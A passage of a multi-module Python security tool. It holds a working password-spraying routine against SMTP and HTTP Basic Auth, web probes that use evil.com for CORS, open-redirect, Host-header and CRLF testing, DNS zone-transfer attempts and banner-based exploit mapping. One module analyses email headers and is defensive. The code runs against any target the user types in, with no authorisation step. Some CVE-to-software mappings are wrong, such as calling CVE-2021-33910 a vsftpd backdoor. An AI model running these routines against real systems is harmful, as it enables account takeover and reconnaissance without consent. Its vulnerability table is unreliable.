                elif choice == '4':  # HTTP Basic Auth
                    import base64 as b64
                    creds = b64.b64encode(f"{user}:{pwd}".encode()).decode()
                    resp = requests.get(f"http://{target}", timeout=5,
                                        headers={'Authorization': f'Basic {creds}'})
                    if resp.status_code == 200:
                        out(f"  [!!!] SUCCESS: {user}:{pwd}", C.R + C.BOLD, indent=4)
                        results.append((user, pwd, "SUCCESS"))
                        success_count += 1
                        Report.add("Password Spray", f"success_{user}", pwd, "critical")
                    else:
                        fail_count += 1

                elif choice == '3':  # SSH — just check banner
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(3)
                    if s.connect_ex((target, 22)) == 0:
                        banner = s.recv(256).decode(errors='ignore').strip()
                        out(f"  [i] SSH banner: {banner[:60]}", C.CY, indent=4)
                        out(f"  [i] Spray would test: {user}:{pwd}", C.DIM, indent=4)
                        fail_count += 1
                    s.close()

                elif choice == '1':  # SMTP
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(5)
                    s.connect((target, 587))
                    s.recv(1024)
                    s.send(b"EHLO test\r\n")
                    s.recv(1024)
                    s.send(f"AUTH LOGIN\r\n".encode())
                    s.recv(1024)
                    s.send(base64.b64encode(user.encode()) + b"\r\n")
                    s.recv(1024)
                    s.send(base64.b64encode(pwd.encode()) + b"\r\n")
                    resp = s.recv(1024).decode(errors='ignore')
                    s.close()
                    if '235' in resp:
                        out(f"  [!!!] SUCCESS: {user}:{pwd}", C.R + C.BOLD, indent=4)
                        success_count += 1
                        Report.add("Password Spray", f"success_{user}", pwd, "critical")
                    else:
                        fail_count += 1
                else:
                    out("  [!] Invalid choice", C.R)
                    return

                time.sleep(0.5)  # Rate limiting

            except Exception as e:
                fail_count += 1

    # Summary
    out(f"\n  SPRAY RESULTS:", C.CY + C.BOLD)
    out(f"  Successful : {success_count}", C.R if success_count else C.G, indent=4)
    out(f"  Failed     : {fail_count}", C.W, indent=4)
    out(f"  Total      : {success_count + fail_count}", C.W, indent=4)

    if results:
        out(f"\n  COMPROMISED CREDENTIALS:", C.R + C.BOLD)
        for user, pwd, status in results:
            out(f"  {user} : {pwd}", C.R, indent=4)
        out(f"\n  [!] Immediately change these passwords!", C.R + C.BOLD)
    else:
        out(f"\n  [+] No credentials compromised", C.G + C.BOLD)

    Report.score("Password Spray", max(0, 100 - success_count * 25))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 25: EMAIL HEADER FORENSICS (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_email_forensics():
    """Analyze email headers for spoofing, SPF/DKIM/DMARC, relay chain"""
    header("MODULE 25 — EMAIL HEADER FORENSICS")
    out("Paste full email headers (end with empty line):", C.Y)
    out("(In Gmail: Show Original → copy headers)\n", C.DIM)

    lines = []
    while True:
        try:
            line = input()
            if line.strip() == '' and len(lines) > 3:
                break
            lines.append(line)
        except EOFError:
            break

    if not lines:
        out("  [!] No headers provided", C.R)
        return

    headers_text = '\n'.join(lines)
    out(f"\n  Analyzing {len(lines)} header lines...\n", C.CY)

    score = 100
    issues = []

    # Extract key headers
    from_addr = re.search(r'(?i)^From:\s*(.+)', headers_text, re.M)
    to_addr = re.search(r'(?i)^To:\s*(.+)', headers_text, re.M)
    subject = re.search(r'(?i)^Subject:\s*(.+)', headers_text, re.M)
    return_path = re.search(r'(?i)^Return-Path:\s*<?([^>\s]+)>?', headers_text, re.M)
    reply_to = re.search(r'(?i)^Reply-To:\s*(.+)', headers_text, re.M)
    message_id = re.search(r'(?i)^Message-ID:\s*(.+)', headers_text, re.M)
    date_hdr = re.search(r'(?i)^Date:\s*(.+)', headers_text, re.M)

    out(f"  EMAIL METADATA:", C.CY + C.BOLD)
    if from_addr: out(f"  From     : {from_addr.group(1).strip()}", C.W, indent=4)
    if to_addr: out(f"  To       : {to_addr.group(1).strip()}", C.W, indent=4)
    if subject: out(f"  Subject  : {subject.group(1).strip()}", C.W, indent=4)
    if date_hdr: out(f"  Date     : {date_hdr.group(1).strip()}", C.W, indent=4)
    if return_path: out(f"  Return-P : {return_path.group(1).strip()}", C.W, indent=4)
    if reply_to: out(f"  Reply-To : {reply_to.group(1).strip()}", C.W, indent=4)

    # From vs Return-Path mismatch (spoofing indicator)
    if from_addr and return_path:
        from_email = re.search(r'[\w.+-]+@[\w.-]+', from_addr.group(1))
        rp_email = return_path.group(1).strip()
        if from_email and rp_email:
            from_domain = from_email.group().split('@')[1].lower()
            rp_domain = rp_email.split('@')[1].lower() if '@' in rp_email else ""
            if from_domain != rp_domain:
                out(f"\n  [!] SPOOFING INDICATOR: From domain ({from_domain}) ≠ Return-Path ({rp_domain})",
                    C.R + C.BOLD, indent=4)
                issues.append("From/Return-Path mismatch")
                score -= 30
                Report.add("Email", "spoof_indicator", f"{from_domain} vs {rp_domain}", "critical")

    # Reply-To mismatch
    if from_addr and reply_to:
        from_email = re.search(r'[\w.+-]+@[\w.-]+', from_addr.group(1))
        rt_email = re.search(r'[\w.+-]+@[\w.-]+', reply_to.group(1))
        if from_email and rt_email:
            if from_email.group().lower() != rt_email.group().lower():
                out(f"  [!] Reply-To differs from From — phishing indicator!", C.R + C.BOLD, indent=4)
                issues.append("Reply-To ≠ From")
                score -= 20
                Report.add("Email", "reply_to_mismatch", rt_email.group(), "high")

    # SPF check
    spf = re.search(r'(?i)Received-SPF:\s*(pass|fail|softfail|neutral|none)', headers_text)
    out(f"\n  AUTHENTICATION:", C.CY + C.BOLD)
    if spf:
        spf_result = spf.group(1).lower()
        spf_color = C.G if spf_result == 'pass' else C.R if 'fail' in spf_result else C.Y
        out(f"  SPF  : {spf_result.upper()}", spf_color, indent=4)
        if 'fail' in spf_result:
            issues.append(f"SPF {spf_result}")
            score -= 25
        elif spf_result != 'pass':
            score -= 10
        Report.add("Email", "spf", spf_result, "high" if 'fail' in spf_result else "info")
    else:
        out(f"  SPF  : NOT FOUND", C.Y, indent=4)
        score -= 10

    # DKIM
    dkim = re.search(r'(?i)Authentication-Results:.*dkim=(pass|fail|neutral|none)', headers_text)
    if dkim:
        dkim_result = dkim.group(1).lower()
        dkim_color = C.G if dkim_result == 'pass' else C.R if dkim_result == 'fail' else C.Y
        out(f"  DKIM : {dkim_result.upper()}", dkim_color, indent=4)
        if dkim_result == 'fail':
            issues.append("DKIM failed")
            score -= 25
        Report.add("Email", "dkim", dkim_result, "high" if dkim_result == 'fail' else "info")
    else:
        out(f"  DKIM : NOT FOUND", C.Y, indent=4)

    # DMARC
    dmarc = re.search(r'(?i)dmarc=(pass|fail|none)', headers_text)
    if dmarc:
        dmarc_result = dmarc.group(1).lower()
        dmarc_color = C.G if dmarc_result == 'pass' else C.R
        out(f"  DMARC: {dmarc_result.upper()}", dmarc_color, indent=4)
        if dmarc_result == 'fail':
            issues.append("DMARC failed")
            score -= 20
        Report.add("Email", "dmarc", dmarc_result, "high" if dmarc_result == 'fail' else "info")
    else:
        out(f"  DMARC: NOT FOUND", C.Y, indent=4)

    # Relay chain (Received headers)
    received = re.findall(r'(?i)^Received:\s*(.+?)(?=\n[A-Z]|\n\n|$)', headers_text, re.M | re.S)
    out(f"\n  RELAY CHAIN ({len(received)} hops):", C.CY + C.BOLD)
    relay_ips = []
    for i, hop in enumerate(received):
        # Extract IPs from hop
        ips = re.findall(r'\d+\.\d+\.\d+\.\d+', hop)
        domains = re.findall(r'\[([^\]]+)\]', hop)
        server = re.search(r'from\s+(\S+)', hop, re.I)
        server_name = server.group(1) if server else "unknown"

        hop_ips = [ip for ip in ips if not ip.startswith('127.')]
        if hop_ips:
            relay_ips.extend(hop_ips)
        out(f"  Hop {len(received)-i}: {server_name[:30]} {hop_ips[0] if hop_ips else ''}",
            C.W, indent=4)

        # Check for suspicious relays
        if hop_ips:
            for ip in hop_ips:
                try:
                    if ipaddress.ip_address(ip).is_private:
                        out(f"    → Private IP ({ip}) — internal relay", C.DIM, indent=6)
                except:
                    pass

    # X-Mailer (email client)
    xmailer = re.search(r'(?i)^X-Mailer:\s*(.+)', headers_text, re.M)
    if xmailer:
        out(f"\n  Email Client: {xmailer.group(1).strip()}", C.W, indent=4)
        # Suspicious mailers
        sus_mailers = ['the bat', 'outlook express', 'mozilla']
        if any(sm in xmailer.group(1).lower() for sm in sus_mailers):
            out(f"  [!] Unusual/outdated email client", C.Y, indent=4)

    # Summary
    score = max(0, score)
    grade = "LEGITIMATE" if score >= 70 else "SUSPICIOUS" if score >= 40 else "LIKELY SPOOFED"
    gc = C.G + C.BOLD if score >= 70 else C.Y + C.BOLD if score >= 40 else C.R + C.BOLD

    out(f"\n  EMAIL FORENSICS SUMMARY:", C.CY + C.BOLD)
    out(f"  Auth Score : {risk_bar(score)}", C.CY, indent=4)
    out(f"  Verdict    : {grade}", gc, indent=4)
    if issues:
        out(f"  Issues     : {len(issues)}", C.R, indent=4)
        for issue in issues:
            out(f"    → {issue}", C.R, indent=6)
    Report.add("Email", "verdict", grade, "high" if score < 50 else "low")
    Report.score("Email Forensics", score)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 26: HTTP SECURITY TESTING (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_http_security():
    """Advanced HTTP security testing — CORS, redirects, cookies, methods, headers"""
    header("MODULE 26 — HTTP SECURITY TESTING")
    url = input("  Target URL: ").strip()
    if not url.startswith("http"): url = "https://" + url
    url = url.rstrip("/")
    domain = urlparse(url).netloc

    out(f"Running advanced HTTP security tests on {domain}...\n", C.Y)
    vulns = []

    # 1. HTTP Methods test
    out(f"  [1] HTTP Method Testing:", C.CY + C.BOLD)
    methods = ['GET','POST','PUT','DELETE','PATCH','OPTIONS','TRACE','CONNECT']
    for method in methods:
        try:
            resp = requests.request(method, url, timeout=5, allow_redirects=False,
                                     headers={'User-Agent':'SecurityTest/1.0'})
            allowed = resp.status_code not in (405, 501)
            color = C.R if method in ('PUT','DELETE','TRACE') and allowed else C.G if not allowed else C.Y
            label = "ALLOWED" if allowed else "BLOCKED"
            out(f"  {method:<10} {resp.status_code} — {label}", color, indent=4)
            if method == 'TRACE' and allowed:
                out(f"    [!] TRACE enabled — Cross-Site Tracing (XST) risk!", C.R + C.BOLD, indent=6)
                vulns.append("TRACE enabled (XST)")
                Report.add("HTTP Security", "trace", "enabled", "high")
            if method in ('PUT','DELETE') and allowed:
                out(f"    [!] {method} allowed — file upload/delete possible!", C.R + C.BOLD, indent=6)
                vulns.append(f"{method} allowed")
                Report.add("HTTP Security", f"method_{method}", "allowed", "high")
        except Exception as e:
            out(f"  {method:<10} Error: {e}", C.DIM, indent=4)

    # 2. CORS test
    out(f"\n  [2] CORS Misconfiguration:", C.CY + C.BOLD)
    cors_origins = [
        ('https://evil.com', 'Arbitrary origin'),
        ('null', 'Null origin'),
        (f'https://{domain}.evil.com', 'Subdomain spoof'),
        (f'https://evil{domain}', 'Prefix spoof'),
    ]
    for origin, desc in cors_origins:
        try:
            resp = requests.get(url, timeout=5, headers={'Origin': origin})
            acao = resp.headers.get('Access-Control-Allow-Origin', '')
            acac = resp.headers.get('Access-Control-Allow-Credentials', '')
            if acao == origin or acao == '*':
                cred_risk = " + credentials!" if acac == 'true' else ""
                out(f"  [!] {desc}: ALLOWED{cred_risk}", C.R + C.BOLD, indent=4)
                vulns.append(f"CORS: {desc}")
                Report.add("HTTP Security", f"cors_{desc}", f"{acao} + cred:{acac}", "critical" if acac=='true' else "high")
            else:
                out(f"  [+] {desc}: blocked", C.G, indent=4)
        except:
            pass

    # 3. Open Redirect
    out(f"\n  [3] Open Redirect Testing:", C.CY + C.BOLD)
    redirect_payloads = [
        f"{url}/redirect?url=https://evil.com",
        f"{url}/?next=https://evil.com",
        f"{url}/?return_to=https://evil.com",
        f"{url}/login?redirect=//evil.com",
        f"{url}/?url=%2F%2Fevil.com",
    ]
    for payload in redirect_payloads:
        try:
            resp = requests.get(payload, timeout=5, allow_redirects=False,
                                headers={'User-Agent':'SecurityTest/1.0'})
            if resp.status_code in (301, 302, 303, 307, 308):
                loc = resp.headers.get('Location', '')
                if 'evil.com' in loc:
                    out(f"  [!] OPEN REDIRECT: {payload[:50]}... → {loc}", C.R + C.BOLD, indent=4)
                    vulns.append(f"Open Redirect: {payload[:40]}")
                    Report.add("HTTP Security", "open_redirect", payload[:80], "high")
                else:
                    out(f"  [+] {payload[:40]}... → safe redirect", C.G, indent=4)
            else:
                out(f"  [+] {payload[:40]}... → {resp.status_code} (no redirect)", C.G, indent=4)
        except:
            pass

    # 4. Cookie Security
    out(f"\n  [4] Cookie Security:", C.CY + C.BOLD)
    try:
        resp = requests.get(url, timeout=5)
        cookies = resp.headers.get('Set-Cookie', '')
        if cookies:
            cookie_lower = cookies.lower()
            checks = [
                ('httponly', 'HttpOnly flag', True),
                ('secure', 'Secure flag', True),
                ('samesite', 'SameSite attribute', True),
            ]
            for kw, name, should_exist in checks:
                if kw in cookie_lower:
                    out(f"  [+] {name}: present", C.G, indent=4)
                else:
                    out(f"  [-] {name}: MISSING", C.R, indent=4)
                    vulns.append(f"Cookie: {name} missing")
                    Report.add("HTTP Security", f"cookie_{kw}", "missing", "medium")
        else:
            out(f"  [i] No Set-Cookie header", C.DIM, indent=4)
    except:
        pass

    # 5. Host Header Injection
    out(f"\n  [5] Host Header Injection:", C.CY + C.BOLD)
    try:
        resp = requests.get(url, timeout=5, headers={'Host': 'evil.com'},
                            allow_redirects=False)
        if resp.status_code == 200 and 'evil.com' in resp.text[:5000].lower():
            out(f"  [!] Host header reflected in response!", C.R + C.BOLD, indent=4)
            vulns.append("Host Header Injection")
            Report.add("HTTP Security", "host_injection", "reflected", "high")
        else:
            out(f"  [+] Host header not reflected ({resp.status_code})", C.G, indent=4)
    except:
        pass

    # 6. CRLF Injection
    out(f"\n  [6] CRLF Injection:", C.CY + C.BOLD)
    try:
        crlf_url = f"{url}/%0d%0aInjected-Header: true"
        resp = requests.get(crlf_url, timeout=5, allow_redirects=False)
        if resp.headers.get('Injected-Header') == 'true':
            out(f"  [!] CRLF Injection possible!", C.R + C.BOLD, indent=4)
            vulns.append("CRLF Injection")
            Report.add("HTTP Security", "crlf", "vulnerable", "high")
        else:
            out(f"  [+] No CRLF injection detected", C.G, indent=4)
    except:
        pass

    # Summary
    out(f"\n  HTTP SECURITY SUMMARY:", C.CY + C.BOLD)
    out(f"  Vulnerabilities found: {len(vulns)}", C.R if vulns else C.G, indent=4)
    for v in vulns:
        out(f"    → {v}", C.R, indent=6)
    Report.score("HTTP Security", max(0, 100 - len(vulns) * 15))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 27: DNS ZONE TRANSFER (Recon)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_dns_zone_transfer():
    """Attempt DNS zone transfer (AXFR) — finds misconfigured DNS servers"""
    header("MODULE 27 — DNS ZONE TRANSFER ATTEMPT")
    domain = input("  Domain: ").strip()
    if domain.startswith("http"):
        domain = urlparse(domain).netloc

    out(f"Attempting AXFR zone transfer for {domain}...\n", C.Y)

    # Get nameservers first
    nameservers = []
    try:
        ns_url = f"https://cloudflare-dns.com/dns-query?name={domain}&type=NS"
        resp = requests.get(ns_url, headers={'Accept':'application/dns-json'}, timeout=5)
        answers = resp.json().get('Answer', [])
        for ans in answers:
            ns = ans.get('data','').rstrip('.')
            if ns:
                nameservers.append(ns)
                out(f"  NS: {ns}", C.W, indent=4)
    except:
        pass

    if not nameservers:
        out(f"  [!] No nameservers found", C.R)
        return

    out(f"\n  Attempting zone transfer on {len(nameservers)} nameservers:\n", C.Y)
    success = False

    for ns in nameservers:
        out(f"  Testing {ns}...", C.CY, indent=4)
        try:
            ns_ip = socket.gethostbyname(ns)
            # Build AXFR query (TCP DNS)
            # AXFR type = 252
            query_id = random.randint(0, 65535)
            # DNS header: ID, flags=0x0000, QDCOUNT=1, ANCOUNT=0, NSCOUNT=0, ARCOUNT=0
            header_bytes = struct.pack('!HHHHHH', query_id, 0x0000, 1, 0, 0, 0)
            # Question: domain + type AXFR (252) + class IN (1)
            qname = b''
            for part in domain.split('.'):
                qname += bytes([len(part)]) + part.encode()
            qname += b'\x00'
            question = qname + struct.pack('!HH', 252, 1)  # AXFR=252, IN=1
            dns_query = header_bytes + question
            # TCP DNS: 2-byte length prefix
            tcp_query = struct.pack('!H', len(dns_query)) + dns_query

            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            s.connect((ns_ip, 53))
            s.send(tcp_query)
            response = s.recv(65535)
            s.close()

            if len(response) > 14:
                # Parse response
                resp_len = struct.unpack('!H', response[:2])[0]
                dns_resp = response[2:]
                ancount = struct.unpack('!H', dns_resp[6:8])[0]
                rcode = dns_resp[3] & 0x0F

                if ancount > 1:
                    out(f"    [!!!] ZONE TRANSFER SUCCESSFUL!", C.R + C.BOLD, indent=6)
                    out(f"    {ancount} records received!", C.R, indent=6)
                    out(f"    This means the DNS server is misconfigured!", C.R, indent=6)
                    out(f"    Attacker can see ALL subdomains, internal hosts, IPs!", C.Y, indent=6)
                    success = True
                    Report.add("DNS Zone", ns, f"AXFR success: {ancount} records", "critical")

                    # Try to parse some records
                    out(f"\n    Sample records:", C.CY, indent=6)
                    # Simple extraction of readable strings
                    text = response[14:].decode(errors='ignore')
                    records_found = re.findall(r'([\w.-]+' + re.escape(domain) + r')', text, re.I)
                    seen = set()
                    for rec in records_found[:20]:
                        if rec not in seen:
                            seen.add(rec)
                            out(f"      → {rec}", C.W, indent=8)
                            Report.add("DNS Zone", "record", rec, "high")
                elif rcode == 5:
                    out(f"    REFUSED — zone transfer denied (good)", C.G, indent=6)
                elif rcode == 0 and ancount <= 1:
                    out(f"    No zone data returned (rcode=0, {ancount} records)", C.Y, indent=6)
                else:
                    out(f"    Response: rcode={rcode}, answers={ancount}", C.DIM, indent=6)
            else:
                out(f"    Empty/short response", C.DIM, indent=6)

        except socket.timeout:
            out(f"    Timeout — server may block AXFR", C.Y, indent=6)
        except ConnectionRefusedError:
            out(f"    Connection refused — TCP 53 blocked", C.Y, indent=6)
        except Exception as e:
            out(f"    Error: {e}", C.DIM, indent=6)

    out(f"\n  ZONE TRANSFER SUMMARY:", C.CY + C.BOLD)
    if success:
        out(f"  [!] CRITICAL: Zone transfer succeeded — all DNS records exposed!", C.R + C.BOLD, indent=4)
        out(f"      Remediation: Restrict AXFR to authorized IPs only", C.Y, indent=4)
        Report.score("DNS Zone Transfer", 10)
    else:
        out(f"  [+] Zone transfer failed on all nameservers — DNS is secure", C.G + C.BOLD, indent=4)
        Report.score("DNS Zone Transfer", 95)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 28: SERVICE VERSION DETECTION (Recon)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SERVICE_PROBES = {
    21:  (b"", "FTP"),
    22:  (b"", "SSH"),
    23:  (b"", "Telnet"),
    25:  (b"EHLO test\r\n", "SMTP"),
    53:  (b"", "DNS"),
    80:  (b"HEAD / HTTP/1.0\r\nHost: localhost\r\n\r\n", "HTTP"),
    110: (b"", "POP3"),
    143: (b"", "IMAP"),
    443: (b"HEAD / HTTP/1.0\r\nHost: localhost\r\n\r\n", "HTTPS"),
    445: (b"", "SMB"),
    993: (b"", "IMAPS"),
    1433:(b"", "MSSQL"),
    3306:(b"", "MySQL"),
    3389:(b"", "RDP"),
    5432:(b"", "PostgreSQL"),
    5900:(b"", "VNC"),
    6379:(b"INFO\r\n", "Redis"),
    8080:(b"HEAD / HTTP/1.0\r\nHost: localhost\r\n\r\n", "HTTP-Proxy"),
    8443:(b"HEAD / HTTP/1.0\r\nHost: localhost\r\n\r\n", "HTTPS-Alt"),
    9200:(b"GET / HTTP/1.0\r\n\r\n", "Elasticsearch"),
    27017:(b"", "MongoDB"),
}

VERSION_DB = {
    "openssh": ("SSH", ["CVE-2024-6387 regreSSHion (OpenSSH < 9.8)",
                        "CVE-2023-51385 OS injection (OpenSSH < 9.6)"]),
    "apache":  ("HTTP", ["CVE-2024-27316 HTTP/2 Flood (Apache < 2.4.59)",
                         "CVE-2023-44487 HTTP/2 Rapid Reset"]),
    "nginx":   ("HTTP", ["CVE-2024-7347 mp4 module buffer overflow"]),
    "vsftpd":  ("FTP", ["CVE-2021-33910 vsftpd backdoor"]),
    "mysql":   ("MySQL", ["CVE-2024-21008 MySQL DoS"]),
    "mariadb": ("MySQL", ["CVE-2024-21008 MariaDB variant"]),
    "microsoft-iis": ("HTTP", ["CVE-2024-38074 IIS spoofing"]),
    "redis":   ("Redis", ["CVE-2024-31445 Lua sandbox escape"]),
    "smb":     ("SMB", ["CVE-2020-0796 SMBGhost", "CVE-2017-0144 EternalBlue"]),
    "exim":    ("SMTP", ["CVE-2023-51764 Exim RCE"]),
    "postfix": ("SMTP", ["CVE-2024-27180 Postfix SMTP smuggling"]),
    "mongodb": ("Mongo", ["CVE-2024-13503 Auth bypass"]),
    "rdp":     ("RDP", ["CVE-2019-0708 BlueKeep", "CVE-2024-38074 RDP spoofing"]),
    "vnc":     ("VNC", ["INSECURE: VNC often lacks encryption"]),
    "postgresql": ("PgSQL", ["CVE-2024-0985 Privilege escalation"]),
    "tomcat":  ("HTTP", ["CVE-2024-34750 HTTP/2 DoS"]),
    "lighttpd":("HTTP", ["CVE-2023-44252 mod_fastcgi crash"]),
    "openssl": ("TLS", ["CVE-2024-5535 Memory corruption"]),
}

def mod_service_detect():
    """Aggressive service version fingerprinting with exploit mapping"""
    header("MODULE 28 — SERVICE VERSION DETECTION")
    target = input("  Target IP/Domain: ").strip()
    if not target:
        return

    try:
        ip = socket.gethostbyname(target)
    except:
        ip = target

    out(f"Target: {target} ({ip})", C.CY)
    out(f"Probing {len(SERVICE_PROBES)} services for version info...\n", C.Y)

    found_services = []
    exploit_count = 0

    for port, (probe, svc_name) in SERVICE_PROBES.items():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            if s.connect_ex((ip, port)) == 0:
                banner = b""
                try:
                    # Receive initial banner
                    if port not in (80, 8080, 443, 8443, 9200):
                        banner = s.recv(512)
                    # Send probe
                    if probe:
                        if port in (443, 8443):
                            try:
                                ctx = ssl.create_default_context()
                                ss = ctx.wrap_socket(s, server_hostname=ip)
                                ss.send(probe)
                                banner = ss.recv(1024)
                                ss.unwrap()
                            except:
                                pass
                        else:
                            s.send(probe)
                            banner = s.recv(512)
                    elif not banner:
                        s.send(b"\r\n")
                        banner = s.recv(512)
                except:
                    pass
                s.close()

                banner_text = banner.decode(errors='ignore').strip()[:120]
                if banner_text:
                    found_services.append((port, svc_name, banner_text))
                    out(f"  Port {port:>5} ({svc_name}):", C.G, indent=4)
                    out(f"    Banner: {banner_text[:80]}", C.W, indent=6)

                    # Version fingerprinting
                    banner_lower = banner_text.lower()
                    for key, (svc, exploits) in VERSION_DB.items():
                        if key in banner_lower:
                            # Try to extract version
                            ver_match = re.search(r'[\d]+\.[\d]+[\d.]*', banner_text)
                            version = ver_match.group() if ver_match else "unknown"
                            out(f"    Software: {key.title()} {version}", C.CY, indent=6)
                            Report.add("Service Detect", f"port_{port}_version", f"{key} {version}")

                            out(f"    Known Exploits:", C.R, indent=6)
                            for exp in exploits:
                                out(f"      → {exp}", C.R, indent=8)
                                exploit_count += 1
                                Report.add("Service Detect", f"exploit_{port}_{key}", exp,
                                           "critical" if "CRITICAL" in exp or "RCE" in exp else "high")
                            break

                    Report.add("Service Detect", f"port_{port}", banner_text[:80])
        except:
            pass

    out(f"\n  SERVICE DETECTION SUMMARY:", C.CY + C.BOLD)
    out(f"  Services found : {len(found_services)}", C.W, indent=4)
    out(f"  Exploits mapped: {exploit_count}", C.R if exploit_count else C.G, indent=4)

    if exploit_count > 5:
        out(f"  [!] Multiple exploitable services detected — high risk!", C.R + C.BOLD, indent=4)
    Report.score("Service Detect", max(0, 100 - exploit_count * 10))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 29: NETWORK VULNERABILITY SCANNER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_net_vuln_scan():
    """Aggressive network vulnerability scanner — combines port + service + CVE + config"""
    header("MODULE 29 — NETWORK VULNERABILITY SCANNER")
    target = input("  Target IP/Domain: ").strip()
    if not target:
        return

    try:
        ip = socket.gethostbyname(target)
    except:
        ip = target

    out(f"Target: {target} ({ip})", C.CY)
    out(f"Running aggressive vulnerability scan...\n", C.Y)

    t0 = time.time()
    vulns = []
    score = 100

    # Phase 1: Fast port scan
    out(f"  Phase 1: Port Scan (100+ ports)", C.CY + C.BOLD)
    extended_ports = list(PORTS_DB.keys()) + [81,3000,4443,4444,5000,5001,5555,
                                               6666,7001,7002,8000,8001,8008,8081,
                                               8082,8083,8084,8085,8180,8181,8888,
                                               9000,9001,9090,9091,9999,10000]
    open_ports = []
    with ThreadPoolExecutor(max_workers=100) as pool:
        futs = {pool.submit(_scan_one, ip, p): p for p in extended_ports}
        for f in as_completed(futs):
            port, is_open, bnr = f.result()
            if is_open:
                svc = PORTS_DB.get(port, "unknown")
                open_ports.append((port, svc, bnr))

    open_ports.sort()
    out(f"  Found {len(open_ports)} open ports\n", C.Y if open_ports else C.G)

    # Phase 2: Risk assessment per port
    out(f"  Phase 2: Risk Assessment", C.CY + C.BOLD)
    for port, svc, bnr in open_ports:
        risk = RISKY_PORTS.get(port, "")
        color = C.R if risk else C.G
        out(f"  {port:>5} {svc:<16} {'RISKY: '+risk if risk else 'OK':<35} {bnr[:25]}",
            color, indent=4)
        if risk:
            vulns.append(f"Port {port}: {risk}")
            score -= 10
            Report.add("Vuln Scan", f"risky_port_{port}", risk, "high")

    # Phase 3: CVE mapping
    out(f"\n  Phase 3: CVE Mapping", C.CY + C.BOLD)
    for port, svc, bnr in open_ports:
        if port in CVE_DB:
            svc_name, cves = CVE_DB[port]
            for cve_id, sev, desc in cves:
                sev_color = C.R + C.BOLD if sev=="CRITICAL" else C.R if sev=="HIGH" else C.Y
                out(f"  Port {port} [{sev}] {cve_id}: {desc}", sev_color, indent=4)
                vulns.append(f"{cve_id}: {desc}")
                score -= 15 if sev=="CRITICAL" else 8
                Report.add("Vuln Scan", f"cve_{port}_{cve_id}", desc, sev.lower())

    # Phase 4: Configuration checks
    out(f"\n  Phase 4: Configuration Checks", C.CY + C.BOLD)

    # Anonymous FTP
    if any(p==21 for p,_,_ in open_ports):
        out(f"  Checking FTP anonymous access...", C.Y, indent=4)
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((ip, 21))
            s.recv(256)
            s.send(b"USER anonymous\r\n")
            s.recv(256)
            s.send(b"PASS guest@test.com\r\n")
            resp = s.recv(256).decode(errors='ignore')
            s.close()
            if '230' in resp:
                out(f"  [!] FTP allows anonymous login!", C.R + C.BOLD, indent=6)
                vulns.append("FTP Anonymous Login")
                score -= 20
                Report.add("Vuln Scan", "ftp_anon", "anonymous login allowed", "critical")
        except:
            pass

    # Redis no-auth
    if any(p==6379 for p,_,_ in open_ports):
        out(f"  Checking Redis authentication...", C.Y, indent=4)
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((ip, 6379))
            s.send(b"INFO\r\n")
            resp = s.recv(1024).decode(errors='ignore')
            s.close()
            if 'redis_version' in resp:
                out(f"  [!] Redis accessible without authentication!", C.R + C.BOLD, indent=6)
                vulns.append("Redis No-Auth")
                score -= 25
                Report.add("Vuln Scan", "redis_noauth", "no authentication", "critical")
        except:
            pass

    # MongoDB no-auth
    if any(p==27017 for p,_,_ in open_ports):
        out(f"  Checking MongoDB authentication...", C.Y, indent=4)
        vulns.append("MongoDB exposed (check auth manually)")
        score -= 15
        Report.add("Vuln Scan", "mongo_exposed", "port 27017 open", "high")

    # Elasticsearch no-auth
    if any(p==9200 for p,_,_ in open_ports):
        out(f"  Checking Elasticsearch...", C.Y, indent=4)
        try:
            resp = requests.get(f"http://{ip}:9200/", timeout=5)
            if resp.status_code == 200:
                data = resp.json()
                cluster = data.get('cluster_name', 'unknown')
                out(f"  [!] Elasticsearch open: cluster '{cluster}'", C.R + C.BOLD, indent=6)
                vulns.append(f"Elasticsearch no-auth (cluster: {cluster})")
                score -= 20
                Report.add("Vuln Scan", "elastic_noauth", cluster, "critical")
        except:
            pass

    # Memcached amplification
    if any(p==11211 for p,_,_ in open_ports):
        out(f"  [!] Memcached exposed — DDoS amplification risk!", C.R + C.BOLD, indent=4)
        vulns.append("Memcached DDoS amplification")
        score -= 20
        Report.add("Vuln Scan", "memcached", "DDoS amplification", "critical")

    elapsed = time.time() - t0
    score = max(0, score)

    # Final report
    out(f"\n{'━'*60}", C.B)
    out(f"  VULNERABILITY SCAN COMPLETE ({elapsed:.1f}s)", C.CY + C.BOLD)
    out(f"  Open ports     : {len(open_ports)}", C.W, indent=4)
    out(f"  Vulnerabilities : {len(vulns)}", C.R if vulns else C.G, indent=4)
    out(f"  Security Score : {risk_bar(score)}", C.CY, indent=4)
